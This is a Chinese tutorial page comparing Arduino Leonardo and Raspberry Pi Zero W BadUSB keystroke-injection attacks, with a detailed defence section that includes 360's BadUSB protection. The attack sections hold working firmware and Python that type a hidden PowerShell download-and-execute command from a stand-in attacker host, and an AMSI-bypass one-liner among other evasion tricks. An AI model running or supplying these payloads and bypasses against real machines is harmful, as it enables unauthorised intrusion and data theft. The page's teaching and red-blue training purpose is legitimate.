---
title: 多平台 BadUSB HID 攻击实战：Arduino Leonardo 与树莓派 Zero W 方案对比
description: 系统对比 Arduino Leonardo 与树莓派 Zero W 两大主流 BadUSB 平台的原理、开发流程、实战优劣势，涵盖 HID
  键盘模拟、P4wnP1 框架、Linux USB Gadget 子系统、PowerShell 载荷投递、MITRE ATT&CK 映射及纵深防御体系，结合 0w1Club
  硬件生态与培训体系提供完整红蓝对抗知识基线。补充 360 安全大脑对 BadUSB 攻击的命名（变形虫）及 360 安全卫士首发的变形虫防护功能，完善该页面的攻防对抗视角。
category: program-analysis
tags:
- BadUSB
- HID Attack
- Arduino Leonardo
- Raspberry Pi Zero W
- P4wnP1
- USB Gadget
- Hardware Security
- Physical Access
- PowerShell
- Social Engineering
- 0w1Club
- Security Research
- Red Teaming
- Blue Teaming
- 360安全大脑
- 变形虫
- 360安全卫士
date: 2018-12-01
updated: '2026-11-21'
---

## 概述

本页面结构化记录 **BadUSB HID 攻击** 的核心原理与多平台实战复现流程，重点对比 **Arduino Leonardo** 与 **树莓派 Zero W** 两大低成本 BadUSB 平台的技术路线差异、开发生态及实战适用场景。文章整合 0w1Club 微信公众号实战分享与社区开源项目，展示如何通过伪装成 HID 键盘设备，在物理接触目标电脑的极短时间窗口内（约 1 秒），注入预设按键序列调用 `Win+R` → `PowerShell` → 下载并执行远程脚本，实现文档搜集、打包、外发的完整攻击链。

> **⚠️ 法律与伦理声明**  
> 本页面仅供安全研究、红蓝对抗演练、硬件安全教学等合法授权场景参考。**严禁**将相关技术用于未经授权的渗透测试、数据窃取或任何违法活动。原文已明确标注「FBI WARNING：本文所涉及的剧情纯属虚构，请勿将这些手段用于安全研究之外的其他领域」。

---

## 平台对比总览：Arduino Leonardo vs 树莓派 Zero W

| 维度 | Arduino Leonardo (ATmega32U4) | 树莓派 Zero W (BCM2835) |
|------|-------------------------------|--------------------------|
| **核心架构** | 单片机，原生 USB 设备控制器 | ARM SoC，Linux 内核 + USB OTG/Device 模式 |
| **HID 实现方式** | `Keyboard.h` / `Mouse.h` 库，固件层直接枚举 | Linux `libcomposite` + `configfs` (USB Gadget 子系统) |
| **开发语言** | C++ (Arduino IDE / PlatformIO) | Shell / Python / C (Linux 用户态) |
| **存储/算力** | 2.5 KB RAM, 32 KB Flash | 512 MB RAM, SD 卡存储, 完整 Linux 环境 |
| **网络能力** | 无 (需外挂模块) | **内置 Wi-Fi / 蓝牙**，可作 C2 信道或数据外发通道 |
| **部署复杂度** | 极低：写固件 → 烧录 → 插入即用 | 中等：烧系统 → 配置 SSH/WiFi → 配置 Gadget → 编写 Payload |
| **稳定性/兼容性** | 极高，标准 HID 设备，跨 OS 免驱 | 受内核版本、UDC 驱动、配置细节影响较大 |
| **隐蔽性** | 体积小，易伪装成 U 盘/充电器 | 体积稍大，需 USB-A 转接板，可伪装成 4G 网卡/充电宝 |
| **扩展性** | 受限于单片机资源 | **极强**：可运行完整后利用框架、抓包、横向移动、C2 代理 |
| **典型项目** | USB Rubber Ducky, CactusWHID (ESP32) | **P4wnP1**, P4wnP1_aloa, WHID, PiZero-HID |
| **适用场景** | 快速 PoC、教学演示、单次按键注入、红队初始访问 | 复杂攻击链、无线远控、内网横向、长期驻留、CTF 硬件题 |

> 🔗 关联社团硬件资源：[[0w1club-hardware-atlas]] 中列出的 **Bad USB** 设备涵盖此类开发板，社团提供租借计划（2 积分/周），可用于线下实战演练。

---

## 攻击原理：HID 设备伪装与按键注入（跨平台通用）

### 核心机制

| 层面 | 说明 |
|------|------|
| **设备枚举** | 无论单片机还是 Linux Gadget，向主机呈现标准 **USB HID Class (0x03)**，子类 **Boot Keyboard (0x01)**，协议 **Keyboard (0x01)**。主机加载标准 `kbdhid.sys` / `hid_apple.ko` 等驱动，**无需用户交互、无需管理员权限**。 |
| **按键注入** | 设备发送 **Input Report**（8 字节：修饰键 + 保留 + 6 个键码）。OS 将其视为真实用户输入，触发焦点窗口的键盘消息循环。 |
| **执行载体** | Windows：`Win+R` → `powershell` → 单行命令。<br>macOS：`Cmd+Space` → `Terminal` → `osascript`/`curl \| bash`。<br>Linux：`Alt+F2` / `Super` → 终端 → 单行命令。 |
| **时间窗口** | 全链路 **0.5~2 秒** 完成，利用「离座倒水/上厕所」等物理社工窗口，极难被察觉。 |

### 为何难以防御

1. **合法设备身份**：HID 设备属于人机交互必需品，EDR/杀毒软件默认放行。
2. **无代码落地 (Stage 1)**：一阶段仅发送按键，无二进制文件写入磁盘，静态查杀无效。
3. **利用可信进程**：PowerShell / Terminal / Bash 为系统签名工具，命令执行极难被行为分析拦截（除非开启 **Constrained Language Mode**、**AMSI** 严格策略或 **SELinux/AppArmor** 限制）。
4. **跨平台通用**：同一套按键逻辑仅需微调键位映射即可在 Win/macOS/Linux 通用。

---

## 安全大脑视角：变形虫命名与首发防护

### 威胁定性与命名溯源

根据 BadUSB 极难辨别的伪装攻击特点，**360 安全大脑** 将其形象地命名为 **「变形虫」攻击**。该命名精准刻画了 BadUSB 的核心欺骗特性：通过固件层篡改，使 USB 设备在枚举阶段伪装成合法的 HID 设备（键盘、鼠标、网卡、存储等），实现「软件层不可见、固件层可控」的攻击形态。

> **核心洞见**：变形虫（BadUSB）所植入的恶意代码，并不在 U 盘日常存放文件的闪存区，而在计算机杀毒软件都无法访问的 **U 盘固件中**。也就是说，「变形虫（BadUSB）攻击」直接从软件攻击变为 **「固件级」攻击**。

### 固件级攻击的防御困境

| 传统防御手段 | 对变形虫的有效性 | 原因 |
|--------------|------------------|------|
| 杀毒软件静态查杀 | ❌ 无效 | 固件代码不在文件系统，AV 无法扫描 |
| 格式化 U 盘 | ❌ 无效 | 仅清空闪存分区，固件区保持不变 |
| 防火墙/网络层拦截 | ❌ 无效 | Stage 1 无网络交互，纯按键注入 |
| 设备控制策略（仅限存储类） | ⚠️ 部分有效 | 变形虫枚举为 HID 键盘，常被放行 |

> **360 安全大脑追踪溯源发现**：网络上存在大量黑客群体和违法分子，通过开发、篡改、植入 U 盘固件恶意程序，并借助各种渠道售卖非法获利，甚至直接利用定制变形虫（BadUSB）发起攻击，严重危及大众计算机数据及财产安全。

### 安全卫士首发「变形虫（BadUSB）防护」功能

在变形虫攻击逐渐蔓延全网的背景下，**360 安全卫士国内首家推出「变形虫（BadUSB）防护」功能**，实现了从固件威胁到行为检测的防御跨越。

#### 核心防护机制

| 能力项 | 技术实现 | 防御价值 |
|--------|----------|----------|
| **实时行为捕捉** | 监控 USB 设备枚举后的异常输入序列（如高频 `Win+R`、`powershell` 调用、编码命令注入） | 绕过固件不可见限制，从 **行为侧** 识别恶意 HID 设备 |
| **自动弹窗拦截** | 发现可疑操作即时弹窗，用户可选择「信任设备」或「拦截可疑操作」 | 将决策权交还用户，阻断「插入即中招」的攻击链 |
| **24 小时威胁防护** | 驱动级常驻监控，无需人工值守 | 覆盖「离座倒水/上厕所」等物理社工窗口 |

#### 用户侧防护建议（360 官方指引）

1. 前往 **weishi.360.cn** 安装最新版 **360 安全卫士**，在功能大全中开启 **「变形虫（BadUSB）防护」**，即可有效拦截此类攻击。
2. 对包括开机、root 等在内的所有密码引入 **多因素认证**，降低凭证被窃取后的风险。
3. 提高安全意识，**切勿随便插入来历不明的 U 盘、鼠标、键盘、充电宝等 USB 外接设备**。
4. 重要文件设置 **二级密码**，防止遭遇此类攻击造成信息泄露。

> 🔗 关联页面：[[360-vulcan-team-vulnerability-research]]（360 Vulcan 团队漏洞研究体系）、[[360bugcloud-vulnerability-response-platform]]（360BugCloud 开源漏洞响应平台）、[[360-netlab-fiber-router-zero-day-botnet-exploitation]]（360 Netlab IoT 威胁追踪）。

---

## 方案一：Arduino Leonardo 实战复现

### 硬件准备

- **Arduino Leonardo**（或兼容 ATmega32U4 的 Pro Micro、Teensy 2.0、CactusWHID 等）
- Micro USB 数据线
- 可选：3D 打印外壳伪装成普通 U 盘/充电器，增强隐蔽性

### 固件编写（标准 Keyboard 库）

```cpp
#include <Keyboard.h>

void setup() {
  Keyboard.begin();
  delay(1000);                  // 等待枚举稳定
  Keyboard.press(KEY_LEFT_GUI); // Win 键
  Keyboard.press('r');          // R 键
  Keyboard.releaseAll();
  delay(500);
  Keyboard.print("powershell -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://attacker.tld/payload.ps1')\"");
  Keyboard.press(KEY_RETURN);
  Keyboard.releaseAll();
}

void loop() {}  // 单次执行即可
```

**关键点解析**：

| 步骤 | 技术细节 |
|------|----------|
| `delay(1000)` | 留出设备枚举、驱动加载时间，避免按键丢失。 |
| `KEY_LEFT_GUI` | 对应 Windows 键，跨键盘布局通用。 |
| `-w hidden` | 隐藏 PowerShell 窗口，降低被发现概率。 |
| `IEX (New-Object Net.WebClient).DownloadString(...)` | 经典单行下载执行模式，兼容 Win7/8/10/11 默认 PowerShell 版本。 |

### 进阶：Ducky Script 兼容与多载荷

- 使用 **`Duckuino`** 或 **`Arduino-Ducky`** 库直接解析 Hak5 Ducky Script，实现脚本复用。
- 结合 **EEPROM** 存储多条载荷，通过板载按钮/跳线帽选择执行。

---

## 方案二：树莓派 Zero W 实战复现

树莓派 Zero W 凭借 **完整 Linux 环境 + 内置 Wi-Fi/蓝牙 + USB OTG Device 模式**，支持两大技术路线：

### 路线 A：P4wnP1 框架（快速部署、功能丰富）

#### 硬件清单

| 组件 | 说明 |
|------|------|
| Raspberry Pi Zero W | 必须 W 版（内置 Wi-Fi/BT） |
| SD 卡 | ≥ 4 GB，Class 10 |
| Pi Zero W USB-A Addon Board | 将 OTG micro-USB 转为标准 USB-A 公头，插入靶机 |
| 读卡器 | 烧录系统 |

#### 系统准备与配置

1. **烧录系统**：推荐 **Raspbian Jessie Lite** (kernel 4.9/4.14)，较新内核 USB Gadget 配置路径有变，避坑。
2. **开启 SSH**：`boot` 分区创建空文件 `ssh`。
3. **预配置 Wi-Fi**：`boot/wpa_supplicant.conf`
   ```conf
   network={
       ssid="YOUR_SSID"
       psk="YOUR_PASSWORD"
       key_mgmt=WPA-PSK
       priority=1
   }
   ```
4. **换源加速**：清华镜像 `jessie` 分支。

#### P4wnP1 安装

```bash
sudo apt-get update
sudo apt-get install git john
git clone --recursive https://github.com/mame82/P4wnP1
cd P4wnP1
./install.sh   # 约 20-40 分钟，含内核模块编译
reboot
```

#### 使用流程

1. 重启后听到「USB 插入音」→ 设备已枚举为 HID/以太网/存储复合设备。
2. 手机/电脑连接热点 **`P4wnP1`** (密码 `MaMe82-P4wnP1`)。
3. SSH `pi@172.24.0.1` 修改 `setup.cfg` 选择 Payload（去掉注释 `#`）。
4. 拔下插入靶机 → 通过热点 Web UI / SSH 触发载荷。

#### 实战体验与局限（源自归档实测）

| 现象 | 原因 | 影响 |
|------|------|------|
| 中文输入法下按键乱序/失效 | P4wnP1 默认发送 US 键码，IME 拦截/转换导致字符错位 | **国内环境实用性大打折扣**，需切换英文输入法或改键码映射 |
| 偶发掉线/重枚举 | Zero W USB OTG 电源管理/驱动不稳定 | 关键时刻掉链子，稳定性不如单片机方案 |
| 功能极其丰富 | 内置 HID、以太网、大容量存储、RNDIS、DNS 欺骗、NTLM 挑战、Wi-Fi 信标注入等 | 适合 **复杂攻击链、无线远控、CTF 硬件题**，非单次按键注入首选 |

> 💡 **建议**：P4wnP1 适合「带 Wi-Fi 远控的 BadUSB」场景；若仅需纯键盘注入，**路线 B 更轻量稳定**。

---

### 路线 B：原生 Linux USB Gadget (libcomposite) 实现纯 HID 键盘

此路线**不依赖 P4wnP1 框架**，直接通过 `configfs` 配置 USB Gadget 子系统，枚举为标准键盘，再通过 `/dev/hidg0` 写入按键报告。体积最小、启动最快、兼容性最好。

#### 核心步骤（基于归档文章整理）

```bash
# 1. 加载 composite 驱动
modprobe libcomposite

# 2. 创建 Gadget 配置目录
cd /sys/kernel/config/usb_gadget/
mkdir -p g1 && cd g1

# 3. 设备描述符 (VID/PID 可自定义，建议用常见键盘厂商值降低怀疑)
echo 0x1d6b > idVendor      # Linux Foundation
echo 0x0104 > idProduct     # Multifunction Composite Gadget
echo 0x0100 > bcdDevice     # v1.0.0
echo 0x0200 > bcdUSB        # USB 2.0

mkdir -p strings/0x409
echo "fedcba9876543210" > strings/0x409/serialnumber
echo "Generic Keyboard" > strings/0x409/manufacturer
echo "USB Keyboard" > strings/0x409/product

# 4. 创建 HID 功能 (Keyboard)
mkdir -p functions/hid.usb0
echo 1 > functions/hid.usb0/protocol      # Keyboard
echo 1 > functions/hid.usb0/subclass      # Boot Interface
echo 8 > functions/hid.usb0/report_length # 8-byte report

# 关键：HID Report Descriptor (标准 104-key Keyboard)
echo -ne \\x05\\x01\\x09\\x06\\xa1\\x01\\x05\\x07\\x19\\xe0\\x29\\xe7\\x15\\x00\\x25\\x01\\x75\\x01\\x95\\x08\\x81\\x02\\x95\\x01\\x75\\x08\\x81\\x03\\x95\\x05\\x75\\x01\\x05\\x08\\x19\\x01\\x29\\x05\\x91\\x02\\x95\\x01\\x75\\x03\\x91\\x03\\x95\\x06\\x75\\x08\\x15\\x00\\x25\\x65\\x05\\x07\\x19\\x00\\x29\\x65\\x81\\x00\\xc0 > functions/hid.usb0/report_desc

# 5. 关联配置并启用
mkdir -p configs/c.1
ln -s functions/hid.usb0 configs/c.1/
mkdir -p configs/c.1/strings/0x409
echo "Config 1: Keyboard" > configs/c.1/strings/0x409/configuration
echo 250 > configs/c.1/MaxPower      # 500 mA

# 6. 绑定 UDC (关键步骤，触发枚举)
ls /sys/class/udc > UDC             # 如 20980000.usb
```

#### 发送按键 (Python 示例)

```python
#!/usr/bin/env python3
import time, sys

HIDG = "/dev/hidg0"

# 标准 8 字节报告: [Modifiers, Reserved, Key1..Key6]
def send(report: bytes):
    with open(HIDG, "wb") as f:
        f.write(report)

def press(mod, key):
    send(bytes([mod, 0, key, 0, 0, 0, 0, 0]))

def release():
    send(b"\x00"*8)

# Win+R
press(0x08, 0x15)   # MOD_GUI_LEFT + KEY_R
release()
time.sleep(0.5)

# powershell ...
cmd = "powershell -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://attacker.tld/payload.ps1')\""
for ch in cmd:
    # 简化：仅处理 ASCII 字母/数字/符号，实际需完整 USB HID Usage Table 映射
    # 建议使用现成库: python-evdev / hid-tools / pynput (uinput) 但此处演示原理
    pass
press(0, 0x28)  # Enter
release()
```

> **工程化建议**：生产实战请使用 **`hid-gadget-test`** (内核自带工具)、**`usb-gadget-hid`** Python 库或 **C 语言直接 write()**，处理完整键码映射、修饰键组合、大小写切换、非 ASCII 字符。

#### 开机自启

将上述配置脚本写入 `/etc/rc.local` 或 systemd 服务 (`Type=oneshot, RemainAfterExit=yes, ExecStart=/usr/local/bin/setup_hid_keyboard.sh`)，插入即攻击，**无需 Wi-Fi、无需 SSH、无框架开销**，稳定性媲美单片机。

---

## 跨平台载荷设计与后利用统一化

无论 Arduino 还是 Pi，Stage 1 仅负责「打开终端 → 执行单行下载命令」。Stage 2 之后完全统一，**建议采用成熟后利用框架**：

| 框架 | 特点 |
|------|------|
| **PowerSploit / Nishang** | PowerShell 经典库，模块化，含 `Get-Keystrokes`、`Invoke-Mimikatz`、`Out-CompressedDll` 等 |
| **Koadic / Empire / Sliver (C2)** | 生成 Stage 1 Stager，自动处理编码、混淆、AMSI 绕过 |
| **自定义脚本** | 如归档所述：遍历 `C:\Users\`、`D:\` 搜集 `*.docx/*.pdf` → `Compress-Archive` → `Send-MailMessage` / `Invoke-WebRequest -Method POST` |

**关键规避技巧**：
- **编码混淆**：`-EncodedCommand` + Base64 + gzip
- **AMSI 绕过**：`[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)`
- **Constrained Language Mode 逃逸**：`powershell -version 2` (若系统仍保留) / 利用 `mshta`/`wscript`/`cscript` 替代
- **无文件落地**：反射式加载 .NET Assembly (`[AppDomain]::CurrentDomain.Load(...)`)

---

## 攻击链建模与 MITRE ATT&CK 映射 (跨平台统一)

| 阶段 | Tactic (TA) | Technique (T) | 说明 |
|------|-------------|---------------|------|
| 物理接触插入 | **Initial Access** | **T1091 - Replication Through Removable Media** | 利用 HID 设备物理插入 |
| 按键注入启动终端 | **Execution** | **T1059.001 - PowerShell** / **T1059.004 - Unix Shell** | 通过 Run/Spotlight/Run Dialog 启动解释器 |
| 载荷下载 | **Command & Control** | **T1105 - Ingress Tool Transfer** | WebClient / curl / wget 下载 Stage 2 |
| 权限维持 | **Persistence** | **T1546.012 - Event Triggered Execution** / **T1053.005 - Scheduled Task** | 注册表 RunOnce / 计划任务 / LaunchAgent |
| 凭证获取 | **Credential Access** | **T1003.001 - LSASS Memory** | Mimikatz / pypykatz / gsecdump |
| 文档搜集 | **Collection** | **T1005 - Data from Local System** | 遍历文档并打包 |
| 数据外发 | **Exfiltration** | **T1041 - Exfiltration Over C2 Channel** / **T1567.002 - Exfiltration to Cloud Storage** | 邮件/HTTP/DNS/Cloud API 回传 |
| 痕迹清理 | **Defense Evasion** | **T1070.001 - Clear Windows Event Logs** / **T1070.004 - File Deletion** | `wevtutil cl` / `Remove-Item -Force` |

> 🔗 关联页面：[[c2-redirectors-malleable-c2-profiles]] (C2 隐匿)、[[memory-scanning-tools-evasion-techniques]] (内存规避)、[[argument-spoofing-edr-evasion]] (命令行混淆)。

---

## 检测与缓解策略：纵深防御体系（含 360 变形虫防护）

### 物理与设备控制层 (最有效)

| 措施 | 实现方式 | 适用平台 |
|------|----------|----------|
| **USB 端口物理锁/胶水封堵** | 服务器/关键终端物理阻断 | 全平台 |
| **USB 设备白名单 (GPO/MDM)** | `Computer Configuration → Administrative Templates → System → Device Installation → Device Installation Restrictions` 仅允许已知 VID/PID | Windows |
| **Linux USBGuard** | `usbguard generate-policy` + `usbguard-daemon` 基于属性规则拦截未授权 Gadget | Linux |
| **macOS TCC / 系统扩展** | 要求用户授权新 HID 设备 (macOS 13+ 可选) | macOS |
| **BIOS/UEFI 禁用 USB 端口** | 固件层面关闭，需物理跳线恢复 | 全平台 |

### 主机执行防护层

| 措施 | 效果 | 部署建议 |
|------|------|----------|
| **PowerShell 受限语言模式 / AppLocker / WDAC** | 阻断 `IEX`、`New-Object Net.WebClient`、反射加载等高危调用 | 设置 `__PSLockdownPolicy` 或配置策略规则 |
| **AMSI + Script Block Logging + Transcription** | 记录并拦截混淆/动态生成的恶意脚本 | 确保 GPO `Turn on PowerShell Script Block Logging` `Turn on PowerShell Transcription` 均启用 |
| **攻击面减少规则 (ASR)** | 规则 `Block credential stealing from LSASS` `Block process creations from PSExec/WMI` 等间接阻断后利用 | Microsoft Defender for Endpoint / GPO `Attack Surface Reduction Rules` |
| **Linux Auditing / Sysmon for Linux / eBPF** | 监控 `execve` 链、异常网络连接、敏感文件访问 | `auditd` 规则 + Falco / Tracee / Tetragon |
| **macOS Endpoint Security Framework** | 实时监控进程创建、文件操作、网络连接 | CrowdStrike / Jamf Protect / Santa |

### 终端安全产品专项防护：360 变形虫（BadUSB）防护

| 产品 | 核心能力 | 部署方式 |
|------|----------|----------|
| **360 安全卫士** | **国内首发**「变形虫（BadUSB）防护」功能：实时捕捉 USB 设备恶意行为（异常按键序列、高危命令注入），自动弹窗拦截，用户可选「信任」或「拦截」 | 前往 `weishi.360.cn` 下载最新版 → 功能大全 → 开启「变形虫（BadUSB）防护」 |
| **360 安全大脑** | 威胁情报溯源：追踪变形虫固件恶意代码分发渠道、黑灰产售卖链条，输出 IoC 与检测规则 | 企业版/政企版联动部署 |

> **防御协同建议**：将 360 变形虫防护的告警事件对接至 SIEM/SOAR 平台，关联 **USB 设备枚举日志 (Event ID 20001/20003)**、**PowerShell 操作日志 (Event ID 4104)**、**进程创建日志 (Event ID 4688)**，构建「插入 → 枚举 → 按键注入 → 进程启动 → 网络外联」全链路检测模型。

### 网络监控与数据防泄露

- **DNS/HTTP 异常外联**：监控非业务域名的 `User-Agent: PowerShell`、`WebClient`、`curl`、`python-requests` 请求。
- **邮件网关 DLP**：拦截含大量文档附件、发件人异常、主题为空的外发邮件。
- **流量基线与 TLS 指纹识别**：识别非标准客户端的 JA3 指纹。

### 人员意识与红蓝演练

- **无人值守锁屏**：强制 `Win+L` / `Ctrl+Cmd+Q` / `Super+L` 及屏保密码策略，缩小物理攻击窗口至 **0 秒**。
- **红蓝对抗演练**：定期开展 **BadUSB 实战演练**，验证检测规则与应急响应流程（含 360 变形虫防护告警处置）。
- **硬件资产管理**：建立授权 USB 设备台账，定期审计未知 VID/PID 设备。

---

## 关联资源与延伸阅读

### 社团培训与硬件生态 (0w1Club)

- [[0w1club-hardware-atlas]] — 0w1Club 硬件图鉴租借计划，含 Bad USB、Proxmark3、Ubertooth One 等设备清单与租借规则。
- [[0w1club-week8-raspberry-pi-training]] — 社团第八期萌新培养「极客之旅——PI的有趣玩法」，含树莓派硬件租借入门。
- [[phishing-website-creation-tutorial]] — 同期第三周「五分钟制作钓鱼网站」培训，展示社会工程学与物理攻击的组合打法。
- [[crypto-basics-xor-stream-cipher-tutorial]] — 第四周密码学入门培训，体现社团「理论+实战」培养体系。

### 安全生态相关页面

- [[360-vulcan-team-vulnerability-research]] — 360 Vulcan 团队 0day 挖掘、漏洞赏金、Pwn 比赛实战体系。
- [[360bugcloud-vulnerability-response-platform]] — 国内首家开源漏洞响应平台，守护千万终端。
- [[360-netlab-fiber-router-zero-day-botnet-exploitation]] — 360 Netlab IoT 僵尸网络追踪与在野 0day 分析。
- [[360-quake-attacker-oriented-features]] — 360 Quake 网络空间测绘在 HVV/红蓝对抗中的实战能力。
- [[360-alpha-lab-pixel-tiyunzong-exploit-chain]] — 360 Alpha Lab 谷歌 Pixel 漏洞利用链获最高赏金纪录。

### 技术深度扩展

| 主题 | 资源 |
|------|------|
| **商业化 BadUSB 平台** | USB Rubber Ducky / Hak5 Ducky Script、CactusWHID (ESP32 Wi-Fi/BLE)、WHID Injector (ESP32) |
| **树莓派生态进阶** | P4wnP1_aloa (更新维护分支)、PiZero-HID、Raspberry Pi 4 Gadget 模式 (双 USB-C/OTG) |
| **HID Report Descriptor 设计** | USB HID Usage Tables (Keyboard/Keyboard Keypad/LED/Consumer) |
| **Linux USB Gadget 子系统** | `Documentation/usb/gadget_configfs.txt`、Kernel.org USB Gadget API Guide |
| **MITRE ATT&CK®** | T1091、T1059.001、T1105 官方技术详情与缓解措施 |
| **蓝队检测工程** | [[memory-scanning-tools-evasion-techniques]]、[[argument-spoofing-edr-evasion]]、[[named-pipe-smb-detection-sysmon]] |

---

## 总结

BadUSB HID 攻击利用 **操作系统对 HID 设备的固有信任** 与 **系统管理工具的强大能力**，在物理接触的极短时间内完成从「按键注入」到「数据外发」的完整杀伤链。

| 平台 | 核心优势 | 核心劣势 | 适用阶段 |
|------|----------|----------|----------|
| **Arduino Leonardo** | 极低成本、即插即用、极高稳定性、体积最小 | 无网络、无存储、无法运行复杂逻辑 | **初始访问、单次按键注入、教学 PoC** |
| **树莓派 Zero W (P4wnP1)** | 功能全、带 Wi-Fi/BT、可作 C2 代理、支持复合设备 | 配置复杂、中文输入法兼容性差、偶发掉线 | **复杂攻击链、无线远控、CTF 硬件题、长期驻留** |
| **树莓派 Zero W (Native Gadget)** | 轻量、启动快、稳定性接近单片机、完全可控 | 需手写报告描述符/键码映射、无现成高级模块 | **纯键盘注入、嵌入式场景、极简红队载荷** |

**防御核心在于「纵深防御」**：
1. **物理层** 限制未授权 USB 设备枚举；
2. **主机层** 锁死脚本解释器高危能力、开启全量日志审计；
3. **终端产品层** 部署 **360 变形虫（BadUSB）防护** 等行为级检测拦截能力；
4. **网络层** 监控异常外联与数据外发；
5. **人员层** 强化无人值守锁屏习惯与红蓝实战演练。

> 本页面旨在为蓝队构建检测规则、红队设计授权演练场景、高校社团开展硬件安全教学提供结构化知识基线。**请严守法律底线与职业道德，仅在授权范围内开展研究。**

## 来源

- [360数字安全-201909-202001_185](../sources/360数字安全-201909-202001_185.md)
